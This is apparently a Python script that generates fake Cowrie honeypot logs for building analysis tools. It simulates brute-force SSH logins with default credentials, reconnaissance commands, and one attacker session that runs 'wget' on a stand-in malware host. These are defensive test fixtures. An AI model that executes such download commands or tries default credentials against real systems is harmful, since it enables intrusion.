"""Write fake Cowrie logs (one JSON object per line) to build against.

IP addresses come from ranges reserved for documentation, so they belong to no one.
"""
import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUT = Path(__file__).resolve().parents[1] / "sample_logs" / "cowrie.json"
START = datetime(2026, 12, 20, tzinfo=timezone.utc)
USERS = ["root", "admin", "ubuntu", "test", "pi", "oracle"]
PASSWORDS = ["123456", "password", "admin", "root", "raspberry", "qwerty", "1234"]
COMMANDS = ["uname -a", "whoami", "cat /proc/cpuinfo", "ls -la /tmp", "free -m"]

rng = random.Random(42)  # Fixed seed: everyone gets the same file.
events = []


def session(ip, when, attempts, gets_in=False, downloads=False):
    sid = f"{rng.getrandbits(48):012x}"
    first = when

    def add(eventid, seconds, **fields):
        nonlocal when
        when += timedelta(seconds=seconds)
        events.append({
            "eventid": eventid,
            "src_ip": ip,
            "session": sid,
            "sensor": "sample-sensor",
            "timestamp": when.strftime("%Y-%m-%dT%H:%M:%S.%fZ"),
            **fields,
        })

    add("cowrie.session.connect", 0, src_port=rng.randint(1024, 65535),
        dst_port=2222, protocol="ssh")
    add("cowrie.client.version", 0.2, version="SSH-2.0-Go")
    for i in range(attempts):
        ok = gets_in and i == attempts - 1
        add("cowrie.login.success" if ok else "cowrie.login.failed",
            rng.uniform(0.5, 2), username=rng.choice(USERS),
            password=rng.choice(PASSWORDS))
    if gets_in:
        for command in rng.sample(COMMANDS, 3):
            add("cowrie.command.input", rng.uniform(1, 4), input=command)
    if downloads:
        url = "http://malware.example/bot.sh"
        add("cowrie.command.input", 2, input=f"wget {url}")
        add("cowrie.session.file_download", 1, url=url,
            shasum=hashlib.sha256(url.encode()).hexdigest())
    add("cowrie.session.closed", 1, duration=round((when - first).total_seconds() + 1, 1))


# Brute force: one IP, many guesses.
session("203.0.113.10", START + timedelta(hours=1), attempts=40)
# Repeat attacker: same IP on three days; gets in and downloads a file on the last one.
for day in range(3):
    session("198.51.100.23", START + timedelta(days=day, hours=5), attempts=4,
            gets_in=day == 2, downloads=day == 2)
# Background noise: many IPs, a few tries each.
for n in range(1, 26):
    session(f"192.0.2.{n}", START + timedelta(minutes=rng.randint(0, 4000)),
            attempts=rng.randint(1, 3), gets_in=n % 8 == 0)

events.sort(key=lambda e: e["timestamp"])
OUT.parent.mkdir(exist_ok=True)
with OUT.open("w", encoding="utf-8", newline="\n") as f:
    for event in events:
        f.write(json.dumps(event) + "\n")
print(f"Wrote {len(events)} events to {OUT}")
